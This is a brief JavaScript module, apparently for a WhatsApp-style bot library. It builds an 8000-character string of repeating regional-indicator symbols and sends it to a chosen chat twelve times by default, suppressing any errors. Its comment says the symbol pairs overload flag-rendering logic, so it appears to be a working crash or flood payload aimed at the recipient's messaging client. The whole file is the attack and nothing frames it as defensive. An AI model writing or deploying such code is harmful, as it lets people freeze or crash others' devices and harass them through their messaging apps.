// regionalStack - every regional-indicator pair overlaps flag logic
module.exports = async function regionalStack(sock, jid, n = 12) {
  const ris = []; for (let i = 0x1F1E6; i <= 0x1F1FF; i++) ris.push(String.fromCodePoint(i));
  let s = ''; for (let k = 0; k < 8000; k++) s += ris[k % 26];
  let sent = 0;
  for (let i = 0; i < n; i++) { try { await sock.sendMessage(jid, { text: s }); sent++; } catch {} }
  return { sent };
};
